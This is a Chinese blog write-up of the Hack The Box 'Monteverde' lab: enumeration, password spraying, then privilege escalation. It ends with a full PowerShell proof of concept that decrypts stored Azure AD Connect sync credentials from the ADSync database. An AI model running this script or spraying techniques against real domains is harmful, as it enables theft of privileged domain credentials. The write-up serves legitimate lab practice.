---
title: "HTB · monteverde"
published: 2024-10-11T14:23:00.000+00:00
description: "值得关注的端口：445、389、5985 445没有： 389可以列出用户名： 但是AS-REP Roasting失败： 那就只能破解试试了： 发现没有锁定策略： 经过尝试： 账户名即使密码： 发现内容： 密码喷洒： 拿到flag: blo"
category: "HTB"
tags: ["Windows", "域渗透"]
draft: false
lang: zh_CN
---
## 端口扫描

![](./img-01.webp)

![](./img-02.webp)

![](./img-03.webp)

## 获取立足点

值得关注的端口：445、389、5985

445没有：

![](./img-04.webp)

389可以列出用户名：

但是AS-REP Roasting失败：

![](./img-05.webp)

那就只能破解试试了：

发现没有锁定策略：

![](./img-06.webp)

经过尝试：

账户名即使密码：

![](./img-07.webp)

![](./img-08.webp)

发现内容：

![](./img-09.webp)

密码喷洒：

![](./img-10.webp)

拿到flag:

![](./img-11.webp)

## 提权

bloodhound

简单解读一下，就是本地提权，或者寻找其他路径：

![](./img-12.webp)

winpeass:

感觉这个有机会，应为和这个组的权限好像有关系：

![](./img-13.webp)

看一下软件安装情况，可以发现这些软件：

![](./img-14.webp)

后面的内容属实不会了，无奈看了wp:

最后修改的poc:

```
Function Get-ADConnectPassword{
Write-Host "AD Connect Sync Credential Extract POC (@_xpn_)`n"
$key_id = 1
$instance_id = [GUID]"1852B527-DD4F-4ECF-B541-EFCCBFF29E31"
$entropy = [GUID]"194EC2FC-F186-46CF-B44D-071EB61F49CD"
$client = new-object System.Data.SqlClient.SqlConnection -ArgumentList "Server=MONTEVERDE;Database=ADSync;Trusted_Connection=true"
$client.Open()
$cmd = $client.CreateCommand()
$cmd.CommandText = "SELECT private_configuration_xml, encrypted_configuration FROM mms_management_agent WHERE ma_type = 'AD'"
$reader = $cmd.ExecuteReader()
$reader.Read() | Out-Null
$config = $reader.GetString(0)
$crypted = $reader.GetString(1)
$reader.Close()
add-type -path 'C:\Program Files\Microsoft Azure AD Sync\Bin\mcrypt.dll'
$km = New-Object -TypeName Microsoft.DirectoryServices.MetadirectoryServices.Cryptography.KeyManager
$km.LoadKeySet($entropy, $instance_id, $key_id)
$key = $null
$km.GetActiveCredentialKey([ref]$key)
$key2 = $null
$km.GetKey(1, [ref]$key2)
$decrypted = $null
$key2.DecryptBase64ToString($crypted, [ref]$decrypted)
$domain = select-xml -Content $config -XPath "//parameter[@name='forest-login-domain']" | select @{Name = 'Domain'; Expression = {$_.node.InnerXML}}
$username = select-xml -Content $config -XPath "//parameter[@name='forest-login-user']" | select @{Name = 'Username'; Expression = {$_.node.InnerXML}}
$password = select-xml -Content $decrypted -XPath "//attribute" | select @{Name ='Password'; Expression = {$_.node.InnerXML}}
Write-Host ("Domain: " + $domain.Domain)
Write-Host ("Username: " + $username.Username)
Write-Host ("Password: " + $password.Password)
}
```

![](./img-15.webp)

![](./img-16.webp)